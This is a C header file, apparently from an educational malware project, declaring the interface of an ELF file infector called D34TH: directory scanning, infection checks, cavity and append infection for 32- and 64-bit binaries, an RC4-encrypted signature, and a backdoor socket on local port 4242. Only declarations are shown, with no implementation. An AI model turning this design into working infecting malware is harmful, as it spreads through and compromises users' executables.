#ifndef D34TH_H
#define D34TH_H

#include <dirent.h> // struct dirent
#include <elf.h> // ElfN_Ehdr, ElfN_Phdr
#include <stddef.h> // size_t, NULL

/* Encrypted signature (RC4) */
#define SIGNATURE "No more running for me, dawg. The reaper's finally calling my name."
#define SIGNATURE_SIZE (sizeof(SIGNATURE) - 1)

#define PORT 4242
#define ADDRESS "127.0.0.1"

#ifdef VERBOSE
# include <stdio.h> // stderr, fprintf()
# define LOG(...) fprintf(stderr, __VA_ARGS__)
#else
# define LOG(...) ((void)0)
#endif

typedef struct s_file {
	const char *path;
	int fd;
	unsigned char *map;
	size_t size;
} t_file;

typedef struct s_elf64 {
	Elf64_Ehdr *ehdr;
	Elf64_Phdr *phdr;
} t_elf64;

typedef struct s_elf32 {
	Elf32_Ehdr *ehdr;
	Elf32_Phdr *phdr;
} t_elf32;

typedef struct s_backdoor {
	int sockfd;

	/* RC4 encrypted signature; orignal:
	 * No more running for me, dawg. The reaper's finally calling my name.
	 */
	uint8_t signature[67];
	uint8_t key;
} t_backdoor;

int backdoor_init(t_backdoor *ctx);
void backdoor_run(t_backdoor *ctx, t_file *file);
void backdoor_close(t_backdoor *ctx);

void scan_directory(t_backdoor *ctx, const char *path);
void process_entry(t_backdoor *ctx, const char *path, struct dirent *entry);
void process_file(t_backdoor *ctx, const char *path);

int file_open(t_file *file, const char *path);
int file_map(t_file *file);
void file_unmap(t_file *file);
void file_close(t_file *file);

bool is_infected(t_file *file);
bool is_valid_elf(t_file *file);
int process_elf(t_file *file);
int sign_generic_append(t_file *file);

int process_elf64(t_file *file);
int parse_elf64(t_file *file, t_elf64 *elf64);
int infect_elf64(t_file *file, t_elf64 *elf64);
int sign_elf64_cavity(t_file *file, t_elf64 *elf64);

int process_elf32(t_file *file);
int parse_elf32(t_file *file, t_elf32 *elf32);
int infect_elf32(t_file *file, t_elf32 *elf32);
int sign_elf32_cavity(t_file *file, t_elf32 *elf32);

#endif
